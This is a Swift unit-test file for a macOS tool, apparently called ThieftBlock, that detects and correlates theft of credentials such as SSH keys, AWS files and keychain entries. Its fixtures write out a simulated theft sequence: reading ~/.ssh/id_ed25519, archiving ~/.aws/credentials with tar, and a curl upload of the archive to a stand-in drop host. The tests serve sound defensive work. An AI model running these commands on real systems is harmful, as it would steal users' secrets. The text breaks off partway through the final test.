import SwiftUI
import XCTest
@testable import ThieftBlock

final class BehavioralIncidentTests: XCTestCase {
    private let appleSig = CodeSignatureSummary(
        isSigned: true,
        isValid: true,
        isApplePlatformBinary: true,
        bundleID: "com.apple.system"
    )

    private let dockerSig = CodeSignatureSummary(
        isSigned: true,
        isValid: true,
        isApplePlatformBinary: false,
        bundleID: "com.docker.docker",
        teamID: "9BNSXJN65R",
        cdHash: "cdhash:docker-backend-v1"
    )

    private let pythonSig = CodeSignatureSummary(
        isSigned: true,
        isValid: true,
        isApplePlatformBinary: false,
        bundleID: "org.python.python",
        teamID: "BMM5U3QVKW",
        cdHash: "cdhash:python312"
    )

    private func observation(_ second: Double, pid: Int32 = 100, vault: String = "shell.ssh",
                             ancestry: [AncestorProcess] = [], command: [String] = ["cat", "test"]) -> AccessEvent {
        let tool = command[0]
        return AccessEvent(
            timestamp: Date(timeIntervalSince1970: 1_766_500_000 + second),
            actor: ProcessInfoRecord(pid: pid, ppid: ancestry.last?.pid ?? 1, executablePath: "/usr/bin/" + tool,
                                     processName: tool, arguments: command, ancestry: ancestry, codeSignature: appleSig,
                                     startTimeMicroseconds: UInt64(pid) * 10),
            vaultID: vault, vaultName: vault, vaultCategory: .shellCredential, touchedPath: "/" + vault,
            verdict: .watched, threatKind: .unauthorizedVaultAccess, reason: "Test", detectionLayer: "VNode/libproc"
        )
    }

    func testSharedOuterProcessCannotCrossSessionOrUnknownGeneration() {
        let parent = AncestorProcess(pid: 5, name: "wrapper", executablePath: "/opt/wrapper", startTimeMicroseconds: 1)
        for boundary in [
            AncestorProcess(pid: 6, name: "zsh", executablePath: "/bin/zsh", startTimeMicroseconds: 2, isInteractiveShell: true),
            AncestorProcess(pid: 6, name: "Terminal", executablePath: "/Applications/Terminal", startTimeMicroseconds: 2),
            AncestorProcess(pid: 6, name: "Code", executablePath: "/Applications/Code", startTimeMicroseconds: 2),
            AncestorProcess(pid: 6, name: "unknown", executablePath: "/opt/unknown")
        ] {
            var other = boundary
            other.pid += 1
            let events = [observation(2, ancestry: [parent, boundary]),
                          observation(1, pid: 101, ancestry: [parent, other])]
            XCTAssertTrue(IncidentCorrelator.correlate(events: events).isEmpty, boundary.name)
        }
    }

    func testChangedAppleOrVendorIdentitySplitsRootAndChildLifetimes() {
        let root = AncestorProcess(pid: 5, name: "worker", executablePath: "/opt/worker", startTimeMicroseconds: 1)
        for chain in [[], [root]] {
            for signature in [appleSig, pythonSig] {
                var before = observation(1, ancestry: chain)
                before.actor.codeSignature = signature
                before.actor.codeSignature.cdHash = "a"
                var after = before
                after.id = UUID()
                after.timestamp.addTimeInterval(1)
                after.actor.codeSignature.cdHash = "b"
                XCTAssertTrue(IncidentCorrelator.correlate(events: [after, before]).isEmpty)
                after.actor.pid += 1
                XCTAssertTrue(IncidentCorrelator.correlate(events: [after, before]).isEmpty)
                after.actor.pid = before.actor.pid
                after.actor.codeSignature = before.actor.codeSignature
                after.actor.startTimeMicroseconds = 5000
                XCTAssertTrue(IncidentCorrelator.correlate(events: [after, before]).isEmpty)
                after.actor.startTimeMicroseconds = nil
                XCTAssertTrue(IncidentCorrelator.correlate(events: [after, before]).isEmpty)
            }
        }
    }

    func testInclusiveWindowsAndStableIDsOnAppendLateArrivalAndPruning() throws {
        let history = [180, 135, 90, 45, 0].map { observation(Double($0)) }
        let first = IncidentCorrelator.index(events: history)
        let original = try XCTUnwrap(first.incident(for: history[0].id))
        XCTAssertEqual(original.events.count, 5)
        let next = [observation(182), observation(181)] + history
        let extended = IncidentCorrelator.index(events: next, previous: first)
        XCTAssertEqual(extended.incidents.count, 2)
        XCTAssertEqual(extended.rebuiltCount, 1)
        XCTAssertEqual(extended.incident(for: history[0].id)?.id, original.id)
        let pruned = IncidentCorrelator.index(events: Array(history.dropLast()), previous: first)
        XCTAssertEqual(pruned.incident(for: history[0].id)?.id, original.id)
        let late = IncidentCorrelator.index(events: history, previous: pruned)
        XCTAssertEqual(late.incident(for: history[0].id)?.id, original.id)
        XCTAssertTrue(IncidentCorrelator.correlate(events: [observation(45.01), observation(0)]).isEmpty)
    }

    func testSearchKeepsFullSeverityAndRestartBoundariesAfterRestoration() async throws {
        let events = [observation(10), observation(9), observation(8, vault: "shell.aws"),
                      observation(4), observation(3), observation(2, vault: "shell.aws"), observation(1, vault: "shell.tokens")]
        let marker = ActivityMarker(.restarted, mode: .watchOnly, timestamp: events[2].timestamp.addingTimeInterval(-1))
        let history = ActivityHistory(events: events, markers: [marker])
        let restored = try JSONDecoder().decode(ActivityHistory.self, from: JSONEncoder().encode(history))
        let worker = ActivityTimeline()
        var query = ActivityQuery(revision: 1)
        let full = await worker.page(for: query, events: restored.events, markers: restored.markers)
        query.searchQuery = "shell.ssh"
        let filtered = await worker.page(for: query, events: restored.events, markers: restored.markers)
        XCTAssertEqual(filtered.items.count, 2)
        guard case .incident(let group) = filtered.items.first else { return XCTFail("Expected related observations") }
        XCTAssertEqual(group.id, full.index.incident(for: events[0].id)?.id)
        XCTAssertEqual(group.severity, .elevated)
        XCTAssertEqual(group.events.count, 3)
        XCTAssertEqual(filtered.matches(group).count, 2)
        let rows = AccessLogFeedRow.rows(for: filtered.items, expandedFolderIDs: [], expandedIncidentIDs: [group.id],
                                         matchingIDs: filtered.matchingIDs)
        XCTAssertEqual(rows.count, 4)
        XCTAssertFalse(rows.contains { $0.id == .event(events[2].id) })
        query.filter = .high
        query.correlateIncidents = false
        let high = await worker.page(for: query, events: events, markers: [marker])
        XCTAssertEqual(high.items.count, 1)
        XCTAssertEqual(high.positions.count, 2)
        let purged = await worker.page(for: ActivityQuery(revision: 2), events: [], markers: [])
        XCTAssertTrue(purged.index.incidents.isEmpty)
    }

    func testEvidenceDoesNotConflateStopRequestsWithSuspensionOrOtherOutcomes() throws {
        let actions: [InterventionOutcome] = [.stopSent, .suspended, .killSent, .openDenied, .resumeSent, .failed, .previousSession]
        let events = actions.enumerated().map { i, action -> AccessEvent in
            var event = observation(-Double(i))
            event.intervention = action
            event.isProcessCurrentlyHeld = action == .stopSent || action == .suspended
            return event
        }
        let first = IncidentCorrelator.index(events: events)
        let group = try XCTUnwrap(first.incident(for: events[0].id))
        let text = try XCTUnwrap(group.signals.first { $0.kind == .evidenceBreakdown }?.detail(lang: .english))
        for phrase in ["1 suspension confirmed", "1 unconfirmed", "SIGKILL", "SIGCONT", "Open denied", "Action failed",
                       "previous session", "do not prove a read was prevented"] {
            XCTAssertTrue(text.contains(phrase), text)
        }
        var resolved = events
        resolved[0].intervention = .resumeSent
        resolved[0].isProcessCurrentlyHeld = false
        let update = IncidentCorrelator.index(events: resolved, previous: first)
        XCTAssertEqual(update.incidents[group.id]?.pendingHeldCount, 1)
        XCTAssertEqual(update.rebuiltCount, 1)
    }

    func testArchiveIntentRequiresCreationAndDoesNotInterpretFilenamesAsOptions() {
        let cases: [([String], Bool)] = [
            (["tar", "-czf", "test.tar", "x.txt"], true), (["tar", "cf", "test.tar", "data"], true),
            (["tar", "-xzf", "test.tar", "-C", "tmp"], false), (["tar", "-tf", "archive"], false),
            (["gzip", "-dc", "backup.gz"], false), (["zip", "-T", "test.zip"], false),
            (["python3", "-c", "zipfile.ZipFile('test.zip', 'r')"], false),
            (["pax", "-rw", "source", "destination"], false), (["ditto", "-c", "file", "file.zip"], true)
        ]
        for (args, expected) in cases {
            let group = IncidentCorrelator.correlate(events: [observation(2, command: args), observation(1, command: args)])
            XCTAssertEqual(group.first?.hasArchiveActivity, expected, args.joined(separator: " "))
        }
    }

    func testIncrementalTimelineMatchesColdBuildAcrossMarkersAndReplacements() async {
        var events = [observation(4), observation(3, pid: 101), observation(2), observation(1, pid: 101)]
        let marker = ActivityMarker(.modeChanged, mode: .watchOnly, timestamp: events[1].timestamp)
        let worker = ActivityTimeline()
        _ = await worker.page(for: ActivityQuery(revision: 1), events: events, markers: [marker])
        var changed = observation(7)
        changed.actor.codeSignature.cdHash = "updated"
        events.insert(contentsOf: [changed, observation(6, pid: 101), observation(5)], at: 0)
        let incremental = await worker.page(for: ActivityQuery(revision: 4), events: events, markers: [marker])
        let cold = await ActivityTimeline().page(for: ActivityQuery(revision: 4), events: events, markers: [marker])
        XCTAssertEqual(incremental.items, cold.items)
        XCTAssertNil(incremental.index.incident(for: changed.id))
        XCTAssertNil(incremental.index.incident(for: events[1].id))
    }

    @MainActor
    func testActivityViewConsumesFocusOnInitialAndLiveIncidentRows() async throws {
        let home = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: home, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: home) }
        let coordinator = ProtectionCoordinator(homeDirectory: home.path, storageDirectory: home.appendingPathComponent("settings"),
                                                autoStartMonitoring: false)
        defer { coordinator.stopMonitoring() }
        let window = NSWindow(contentRect: NSRect(x: 0, y: 0, width: 950, height: 600),
                              styleMask: [.borderless], backing: .buffered, defer: false)
        defer { window.contentView = nil }
        let base = Date()
        func add(_ offset: Double) -> UUID {
            var event = observation(offset)
            event.timestamp = base.addingTimeInterval(offset)
            coordinator.ingestDetectedEvent(event)
            return event.id
        }
        let first = add(1)
        _ = add(2)
        coordinator.focusEventInAccessLog(first)
        let host = NSHostingView(rootView: LiveAccessLogView(coordinator: coordinator))
        window.contentView = host
        for pass in 0..<2 {
            if pass == 1 { coordinator.focusEventInAccessLog(add(3)) }
            for _ in 0..<100 where coordinator.focusedEventID != nil {
                host.layoutSubtreeIfNeeded()
                try await Task.sleep(for: .milliseconds(20))
            }
            XCTAssertNil(coordinator.focusedEventID)
        }
        XCTAssertEqual(coordinator.accessLog.count, 3)
    }

    func testLargeHistoryReusesUnchangedIncidentsAndUpdatesOnlyLiveBurst() async {
        let events = (0..<10_000).map { observation(-Double($0), pid: Int32(100 + $0 / 2)) }
        let worker = ActivityTimeline()
        let start = ContinuousClock.now
        let first = await worker.page(for: ActivityQuery(revision: 1), events: events, markers: [])
        let loaded = ContinuousClock.now
        XCTAssertEqual(first.index.incidents.count, 5000)
        let updated = await worker.page(for: ActivityQuery(revision: 2), events: [observation(1)] + events, markers: [])
        let refreshed = ContinuousClock.now
        XCTAssertEqual(updated.index.rebuiltCount, 1)
        XCTAssertEqual(updated.index.incident(for: events[0].id)?.events.count, 3)
        let burst = (0..<10_000).map { observation(-Double($0) / 100) }
        let burstStart = ContinuousClock.now
        let single = await worker.page(for: ActivityQuery(revision: 3), events: burst, markers: [])
        XCTAssertEqual(single.index.incidents.count, 1)
        XCTAssertEqual(single.index.incident(for: burst[0].id)?.events.count, burst.count)
        print("INC 10k: pairs \(start.duration(to: loaded)), append \(loaded.duration(to: refreshed)), burst \(burstStart.duration(to: .now))")
    }

    func testMultiVaultArchiveDecoyAndNetworkBurstProducesSingleExpandableIncident() throws {
        let base = Date(timeIntervalSince1970: 1_766_500_000)
        let terminalAnc = AncestorProcess(
            pid: 400,
            name: "Terminal",
            executablePath: "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal",
            startTimeMicroseconds: 1_766_490_000_000_000
        )
        let interactiveZsh = AncestorProcess(
            pid: 450,
            name: "zsh",
            executablePath: "/bin/zsh",
            scriptPath: nil,
            startTimeMicroseconds: 1_766_490_100_000_000,
            isInteractiveShell: true
        )
        let scriptRoot = AncestorProcess(
            pid: 5100,
            name: "bash",
            executablePath: "/bin/bash",
            scriptPath: "/tmp/collect.sh",
            startTimeMicroseconds: 1_766_500_000_100_000,
            isInteractiveShell: false
        )
        let chain = [terminalAnc, interactiveZsh, scriptRoot]

        let sshRead = AccessEvent(
            timestamp: base.addingTimeInterval(1),
            actor: ProcessInfoRecord(
                pid: 5101,
                ppid: 5100,
                executablePath: "/bin/cat",
                processName: "cat",
                arguments: ["/bin/cat", "/Users/test/.ssh/id_ed25519"],
                ancestry: chain,
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_500_001_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys (.ssh)",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_ed25519",
            operation: "reads",
            verdict: .stopped,
            threatKind: .shellOrScriptSecretAccess,
            reason: "Script read SSH key",
            detectionLayer: "EVFILT_PROC/Exec",
            intervention: .killSent
        )

        let decoyHit = AccessEvent(
            timestamp: base.addingTimeInterval(2),
            actor: ProcessInfoRecord(
                pid: 5102,
                ppid: 5100,
                executablePath: "/bin/cat",
                processName: "cat",
                arguments: ["/bin/cat", "/Users/test/.aws-prod-canary/credentials"],
                ancestry: chain,
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_500_002_000_000
            ),
            vaultID: "canary.honeypot",
            vaultName: "Canary Decoy",
            vaultCategory: .canaryTrap,
            touchedPath: "/Users/test/.aws-prod-canary/credentials",
            operation: "open file observed",
            verdict: .alertOnly,
            threatKind: .canaryTripwire,
            reason: "Touched decoy canary",
            detectionLayer: "VNode/libproc",
            intervention: .alertOnly
        )

        let interleavedSafari1 = AccessEvent(
            timestamp: base.addingTimeInterval(2.5),
            actor: ProcessInfoRecord(
                pid: 900,
                ppid: 1,
                executablePath: "/Applications/Safari.app/Contents/MacOS/Safari",
                processName: "Safari",
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_400_000_000_000
            ),
            vaultID: "browser.safari",
            vaultName: "Safari",
            vaultCategory: .browser,
            touchedPath: "/Users/test/Library/Cookies/Cookies.binarycookies",
            verdict: .allowed,
            threatKind: .ownerAccess,
            reason: "Verified Safari owner",
            detectionLayer: "VNode/libproc"
        )

        let archiveStep = AccessEvent(
            timestamp: base.addingTimeInterval(3),
            actor: ProcessInfoRecord(
                pid: 5103,
                ppid: 5100,
                executablePath: "/usr/bin/tar",
                processName: "tar",
                arguments: ["/usr/bin/tar", "-czf", "/tmp/stage.tgz", "/Users/test/.aws/credentials"],
                ancestry: chain,
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_500_003_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS & S3 Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            operation: "reads",
            verdict: .stopped,
            threatKind: .shellOrScriptSecretAccess,
            reason: "Archived AWS credentials",
            detectionLayer: "EVFILT_PROC/Exec",
            intervention: .killSent
        )

        let networkStep = AccessEvent(
            timestamp: base.addingTimeInterval(4),
            actor: ProcessInfoRecord(
                pid: 5104,
                ppid: 5100,
                executablePath: "/usr/bin/curl",
                processName: "curl",
                arguments: [
                    "/usr/bin/curl",
                    "-H", "Authorization: Bearer super-secret-live-token",
                    "-F", "file=@/tmp/stage.tgz",
                    "https://example.invalid/drop"
                ],
                ancestry: chain,
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_500_004_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS & S3 Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            operation: "transfers",
            verdict: .held,
            threatKind: .heuristicDataLeak,
            reason: "Outbound upload command",
            detectionLayer: "CLI Guard",
            isProcessCurrentlyHeld: true,
            intervention: .suspended
        )

        // Newest-first feed as stored in ProtectionCoordinator.accessLog
        let newestFirstFeed = [networkStep, archiveStep, interleavedSafari1, decoyHit, sshRead]

        let items = AccessLogGrouping.timeline(
            events: newestFirstFeed,
            markers: [],
            groupByApp: true,
            correlateIncidents: true
        )
        XCTAssertEqual(items.count, 2, "Burst should become one expandable incident while keeping Safari separate")

        guard case .incident(let incident) = items[0] else {
            return XCTFail("Expected leading item to be a correlated incident")
        }
        guard case .single(let safariSingle) = items[1] else {
            return XCTFail("Expected single interleaved Safari allowed access to remain intact")
        }
        XCTAssertEqual(safariSingle.id, interleavedSafari1.id)

        // Original events remain intact in newest-first order
        XCTAssertEqual(incident.events, [networkStep, archiveStep, decoyHit, sshRead])
        XCTAssertEqual(incident.severity, .high)
        XCTAssertEqual(incident.pendingHeldCount, 1)
        XCTAssertEqual(incident.primaryEvent.id, networkStep.id)
        XCTAssertEqual(incident.distinctVaultIDs.count, 3)
        XCTAssertTrue(incident.hasDecoyHit)
        XCTAssertTrue(incident.hasArchiveActivity)
        XCTAssertTrue(incident.hasNetworkObservation)
        XCTAssertEqual(incident.actorTitle(lang: .english), "bash (collect.sh)")

        let signalKinds = Set(incident.signals.map(\.kind))
        XCTAssertTrue(signalKinds.contains(.correlationBasis))
        XCTAssertTrue(signalKinds.contains(.distinctVaults))
        XCTAssertTrue(signalKinds.contains(.decoyHit))
        XCTAssertTrue(signalKinds.contains(.archiveActivity))
        XCTAssertTrue(signalKinds.contains(.networkObservation))
        XCTAssertTrue(signalKinds.contains(.evidenceBreakdown))

        // Bilingual explanations & non-overclaiming language
        for lang in [ResolvedLanguage.english, .polish] {
            let report = incident.formattedIncidentReport(lang: lang)
            XCTAssertFalse(report.contains("super-secret-live-token"), "Report must respect secret redaction")
            XCTAssertFalse(report.contains("collect.sh"))
            XCTAssertFalse(report.contains("/Users/"))
            XCTAssertTrue(report.contains("PID \(incident.anchor.anchorPID)"))
        }
        let netDetailEN = try XCTUnwrap(incident.signals.first { $0.kind == .networkObservation }?.detail(lang: .english))
        XCTAssertTrue(netDetailEN.contains("do not confirm data left the Mac"))
        let evidenceEN = try XCTUnwrap(incident.signals.first { $0.kind == .evidenceBreakdown }?.detail(lang: .english))
        XCTAssertTrue(evidenceEN.contains("do not prove a read was prevented"))

        // Feed row collapse & expansion
        let collapsedRows = AccessLogFeedRow.rows(for: items, expandedFolderIDs: [], expandedIncidentIDs: [])
        XCTAssertEqual(collapsedRows.map(\.id), [.incident(incident.id), .event(interleavedSafari1.id)])

        let expandedRows = AccessLogFeedRow.rows(for: items, expandedFolderIDs: [], expandedIncidentIDs: [incident.id])
        XCTAssertEqual(
            expandedRows.map(\.id),
            [
                .incident(incident.id),
                .event(networkStep.id),
                .event(archiveStep.id),
                .event(decoyHit.id),
                .event(sshRead.id),
                .event(interleavedSafari1.id)
            ]
        )
    }

    func testPIDReuseAndChangedCodeIdentityDoNotMergeOrInflateSeverity() throws {
        let base = Date(timeIntervalSince1970: 1_766_510_000)

        // Same PID 4242, same binary, but distinct kernel birth timestamps (PID reuse)
        let firstGeneration = AccessEvent(
            timestamp: base,
            actor: ProcessInfoRecord(
                pid: 4242,
                executablePath: "/bin/cat",
                processName: "cat",
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_510_000_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_rsa",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watch Only"
        )
        let reusedPIDGeneration = AccessEvent(
            timestamp: base.addingTimeInterval(1.0),
            actor: ProcessInfoRecord(
                pid: 4242,
                executablePath: "/bin/cat",
                processName: "cat",
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_510_001_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watch Only"
        )

        let incidents = IncidentCorrelator.correlate(events: [reusedPIDGeneration, firstGeneration])
        XCTAssertTrue(incidents.isEmpty, "Recycled PID with a new birth timestamp must not correlate")

        // Same PID and birth timestamp, but different code digest (binary replaced on disk before exec)
        let unsignedA = AccessEvent(
            timestamp: base,
            actor: ProcessInfoRecord(
                pid: 6000,
                executablePath: "/tmp/helper",
                processName: "helper",
                codeSignature: CodeSignatureSummary(isSigned: false, isValid: false, cdHash: "sha256:aaaa1111"),
                startTimeMicroseconds: 1_766_510_000_500_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_ed25519",
            verdict: .stopped,
            threatKind: .unauthorizedVaultAccess,
            reason: "Stopped"
        )
        let unsignedReplaced = AccessEvent(
            timestamp: base.addingTimeInterval(0.5),
            actor: ProcessInfoRecord(
                pid: 6000,
                executablePath: "/tmp/helper",
                processName: "helper",
                codeSignature: CodeSignatureSummary(isSigned: false, isValid: false, cdHash: "sha256:bbbb2222"),
                startTimeMicroseconds: 1_766_510_000_500_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            verdict: .stopped,
            threatKind: .unauthorizedVaultAccess,
            reason: "Stopped"
        )
        XCTAssertTrue(
            IncidentCorrelator.correlate(events: [unsignedReplaced, unsignedA]).isEmpty,
            "Different code digests must never merge even on matching PID and birth timestamp"
        )

        // Legacy decoded record without startTimeMicroseconds remains backward-compatible and unmerged
        let legacyJSON = """
        {
          "pid": 4242,
          "ppid": 1,
          "uid": 501,
          "executablePath": "/bin/cat",
          "processName": "cat",
          "arguments": ["/bin/cat"],
          "suspiciousFlags": [],
          "ancestry": [],
          "codeSignature": {
            "isSigned": true,
            "isValid": true,
            "isApplePlatformBinary": true,
            "isAdHoc": false
          }
        }
        """.data(using: .utf8)!
        let decodedLegacyActor = try JSONDecoder().decode(ProcessInfoRecord.self, from: legacyJSON)
        XCTAssertNil(decodedLegacyActor.startTimeMicroseconds)
        let legacyEvent = AccessEvent(
            timestamp: base.addingTimeInterval(2.0),
            actor: decodedLegacyActor,
            vaultID: "shell.kube",
            vaultName: "Kubernetes",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.kube/config",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Legacy Watch Only"
        )
        XCTAssertTrue(IncidentCorrelator.correlate(events: [legacyEvent, reusedPIDGeneration]).isEmpty)
    }

    func testUnrelatedSiblingsUnderInteractiveShellOrIDEAndUnconfirmedAtimeStaySeparate() {
        let base = Date(timeIntervalSince1970: 1_766_520_000)
        let interactiveShell = AncestorProcess(
            pid: 1200,
            name: "zsh",
            executablePath: "/bin/zsh",
            scriptPath: nil,
            startTimeMicroseconds: 1_766_519_000_000_000,
            isInteractiveShell: true
        )

        // Two separate user commands typed in the same interactive zsh tab
        let userCmd1 = AccessEvent(
            timestamp: base,
            actor: ProcessInfoRecord(
                pid: 1201,
                ppid: 1200,
                executablePath: "/bin/cat",
                processName: "cat",
                arguments: ["cat", "/Users/test/.ssh/id_ed25519"],
                ancestry: [interactiveShell],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_520_000_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_ed25519",
            verdict: .held,
            threatKind: .shellOrScriptSecretAccess,
            reason: "Held"
        )
        let userCmd2 = AccessEvent(
            timestamp: base.addingTimeInterval(3),
            actor: ProcessInfoRecord(
                pid: 1202,
                ppid: 1200,
                executablePath: "/usr/bin/tar",
                processName: "tar",
                arguments: ["tar", "-czf", "/tmp/backup.tgz", "/Users/test/.aws/credentials"],
                ancestry: [interactiveShell],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_520_003_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            verdict: .held,
            threatKind: .shellOrScriptSecretAccess,
            reason: "Held"
        )

        XCTAssertTrue(
            IncidentCorrelator.correlate(events: [userCmd2, userCmd1]).isEmpty,
            "Independent commands typed in an interactive shell must not merge or combine severity"
        )

        // Two unrelated tools spawned by the same multi-tenant IDE host
        let ideParent = AncestorProcess(
            pid: 3300,
            name: "Code Helper (Plugin)",
            executablePath: "/Applications/Visual Studio Code.app/Contents/Frameworks/Code Helper (Plugin).app/Contents/MacOS/Code Helper (Plugin)",
            startTimeMicroseconds: 1_766_515_000_000_000
        )
        let ideChildGit = AccessEvent(
            timestamp: base.addingTimeInterval(4),
            actor: ProcessInfoRecord(
                pid: 3301,
                ppid: 3300,
                executablePath: "/usr/bin/git",
                processName: "git",
                ancestry: [ideParent],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_520_004_000_000
            ),
            vaultID: "shell.tokens",
            vaultName: "Developer Tokens",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.git-credentials",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watched"
        )
        let ideChildPython = AccessEvent(
            timestamp: base.addingTimeInterval(5),
            actor: ProcessInfoRecord(
                pid: 3302,
                ppid: 3300,
                executablePath: "/opt/homebrew/bin/python3",
                processName: "python3",
                ancestry: [ideParent],
                codeSignature: pythonSig,
                startTimeMicroseconds: 1_766_520_005_000_000
            ),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/config",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watched"
        )
        XCTAssertTrue(
            IncidentCorrelator.correlate(events: [ideChildPython, ideChildGit]).isEmpty,
            "Unrelated child executables under a multi-tenant IDE host must stay separate"
        )

        // Unconfirmed APFS access-time timestamp hint must not correlate
        let unconfirmedAtime = AccessEvent(
            timestamp: base.addingTimeInterval(5.2),
            actor: ProcessInfoRecord(pid: 0, executablePath: "", processName: "Unknown reader"),
            vaultID: "shell.aws",
            vaultName: "AWS Credentials",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.aws/credentials",
            operation: "access time changed",
            verdict: .alertOnly,
            threatKind: .unauthorizedVaultAccess,
            reason: "Access time changed. Reader unknown.",
            detectionLayer: "APFS Atime Sentinel",
            intervention: .alertOnly
        )
        XCTAssertFalse(IncidentCorrelator.isEligibleForCorrelation(unconfirmedAtime))
    }

    func testRepeatedOpensAndDockerStyleSiblingHelperBurstDoNotInflateSeverity() throws {
        let base = Date(timeIntervalSince1970: 1_766_530_000)

        // 1. Repeated opens of 5 files inside the same vault by one verified Python process
        let repeatedOpens: [AccessEvent] = (0..<5).reversed().map { i in
            AccessEvent(
                timestamp: base.addingTimeInterval(TimeInterval(i)),
                actor: ProcessInfoRecord(
                    pid: 7700,
                    executablePath: "/opt/homebrew/bin/python3",
                    processName: "python3",
                    arguments: ["python3", "check_keys.py"],
                    codeSignature: pythonSig,
                    startTimeMicroseconds: 1_766_530_000_000_000
                ),
                vaultID: "shell.ssh",
                vaultName: "SSH Keys (.ssh)",
                vaultCategory: .shellCredential,
                touchedPath: "/Users/test/.ssh/key_\(i)",
                operation: "open file observed",
                verdict: .watched,
                threatKind: .unauthorizedVaultAccess,
                reason: "Watch Only",
                detectionLayer: "VNode/libproc"
            )
        }
        let repeatIncidents = IncidentCorrelator.correlate(events: repeatedOpens)
        XCTAssertEqual(repeatIncidents.count, 1)
        let repeatInc = try XCTUnwrap(repeatIncidents.first)
        XCTAssertEqual(repeatInc.events.count, 5)
        XCTAssertEqual(repeatInc.distinctVaultIDs, ["shell.ssh"])
        XCTAssertEqual(repeatInc.severity, .low, "Repeated opens in one vault must not inflate severity")
        XCTAssertTrue(repeatInc.signals.contains { $0.kind == .singleVaultRepeat })

        // 2. Docker-style burst of 8 short-lived sibling helper invocations under com.docker.backend
        let dockerBackendBirth: UInt64 = 1_766_500_888_000_000
        let dockerAncestor = AncestorProcess(
            pid: 89969,
            name: "com.docker.backend",
            executablePath: "/Applications/Docker.app/Contents/MacOS/com.docker.backend",
            startTimeMicroseconds: dockerBackendBirth
        )
        let credHelperSig = CodeSignatureSummary(
            isSigned: true,
            isValid: true,
            bundleID: "com.docker.docker",
            teamID: "9BNSXJN65R",
            cdHash: "cdhash:docker-cred-osxkeychain"
        )

        var dockerBurst: [AccessEvent] = []
        for idx in (0..<8).reversed() {
            let helperPID = Int32(90100 + idx)
            let credHelperAnc = AncestorProcess(
                pid: helperPID - 50,
                name: "docker-credential-osxkeychain",
                executablePath: "/Applications/Docker.app/Contents/Resources/bin/docker-credential-osxkeychain",
                startTimeMicroseconds: dockerBackendBirth + UInt64(idx * 10_000)
            )
            let ev = AccessEvent(
                timestamp: base.addingTimeInterval(10 + Double(idx) * 0.25),
                actor: ProcessInfoRecord(
                    pid: helperPID,
                    ppid: credHelperAnc.pid,
                    executablePath: "/usr/bin/security",
                    processName: "security",
                    arguments: ["/usr/bin/security", "find-generic-password", "-s", "Docker Desktop", "-w"],
                    ancestry: [dockerAncestor, credHelperAnc],
                    codeSignature: credHelperSig.isApplePlatformBinary ? credHelperSig : appleSig,
                    startTimeMicroseconds: dockerBackendBirth + UInt64(idx * 10_000 + 2_000)
                ),
                vaultID: "pm.keychain",
                vaultName: "macOS Keychain",
                vaultCategory: .passwordManager,
                touchedPath: "Keychain lookup (Docker Desktop)",
                operation: "executes",
                verdict: .held,
                threatKind: .keychainCLIDump,
                reason: "Keychain lookup",
                detectionLayer: "CLI Guard",
                isProcessCurrentlyHeld: idx == 7,
                intervention: idx == 7 ? .suspended : .exited
            )
            dockerBurst.append(ev)
        }

        let dockerIncidents = IncidentCorrelator.correlate(events: dockerBurst)
        XCTAssertEqual(dockerIncidents.count, 1, "Docker sibling helper burst must collapse into one incident")
        let dockerInc = try XCTUnwrap(dockerIncidents.first)
        XCTAssertEqual(dockerInc.events.count, 8)
        XCTAssertEqual(dockerInc.distinctPIDs.count, 8)
        XCTAssertEqual(dockerInc.anchor.anchorPID, 89969)
        XCTAssertEqual(dockerInc.actorTitle(lang: .english), "com.docker.backend")
        XCTAssertEqual(dockerInc.severity, .low, "Burst of sibling helpers on a single vault must stay low severity")
    }

    func testOrdinaryBackupsAndLocalSyncDoNotInflateSeverityOrMisclassifyNetwork() throws {
        let base = Date(timeIntervalSince1970: 1_766_540_000)
        let backupdSig = CodeSignatureSummary(
            isSigned: true,
            isValid: true,
            isApplePlatformBinary: true,
            bundleID: "com.apple.backupd"
        )
